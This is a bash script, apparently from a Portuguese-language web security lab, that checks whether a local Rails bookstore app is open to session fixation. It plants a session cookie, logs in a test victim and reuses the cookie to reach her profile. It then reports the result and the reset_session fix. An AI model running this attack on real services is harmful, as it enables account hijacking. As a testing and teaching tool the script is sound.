#!/bin/bash
BASE="http://localhost:3000"
ATTACKER_JAR="/tmp/attacker_session.txt"
VICTIM_JAR="/tmp/victim_session.txt"

echo "======================================================="
echo "DESAFIO 09 — Session Fixation"
echo "======================================================="
echo ""

echo "PASSO 1: Obtendo session ID anônimo (como atacante)..."
echo ""

curl -s -c "$ATTACKER_JAR" "$BASE/" -o /dev/null

SESSION_ID=$(grep "_bookstore_session" "$ATTACKER_JAR" 2>/dev/null | awk '{print $NF}')

if [ -z "$SESSION_ID" ]; then
  echo "ERRO: Não foi possível obter session ID."
  echo "Verifique se o servidor está rodando em $BASE"
  exit 1
fi

echo "Session ID obtido: ${SESSION_ID:0:40}..."
echo ""

echo "PASSO 2: Simulando login da vítima (Alice) com session ID fixado..."
echo "(Em ataque real: vítima recebe link com o cookie pré-definido)"
echo ""

curl -s \
  -b "_bookstore_session=$SESSION_ID" \
  -c "$VICTIM_JAR" \
  -X POST "$BASE/login" \
  -d "email=alice%40user.com&password=password123" \
  -L -o /dev/null

echo "Login da vítima concluído."
echo ""

echo "PASSO 3: Atacante acessa a conta usando o session ID original..."
echo ""

RESPONSE=$(curl -s \
  -b "_bookstore_session=$SESSION_ID" \
  "$BASE/users/profile")

if echo "$RESPONSE" | grep -q "alice@user.com\|Alice\|Meu Perfil"; then
  echo "✓ VULNERÁVEL — Atacante está autenticado como Alice!"
  echo "  Evidência: página de perfil retornada com dados de Alice"
  echo ""
  echo "  Trecho da resposta:"
  echo "$RESPONSE" | grep -o "alice@user.com\|Alice Silva\|Meu Perfil" | head -3
elif echo "$RESPONSE" | grep -q "login\|Login\|Faça login"; then
  echo "✓ SEGURO — Servidor regenerou o session ID após login (reset_session)."
  echo "  O atacante foi redirecionado para o login."
else
  echo "Resposta HTTP obtida. Verifique manualmente o conteúdo."
  echo "Primeiros 200 chars: ${RESPONSE:0:200}"
fi

echo ""
echo "======================================================="
echo "CORREÇÃO: adicionar reset_session antes de session[:user_id]="
echo "  em app/controllers/sessions_controller.rb"
echo "======================================================="
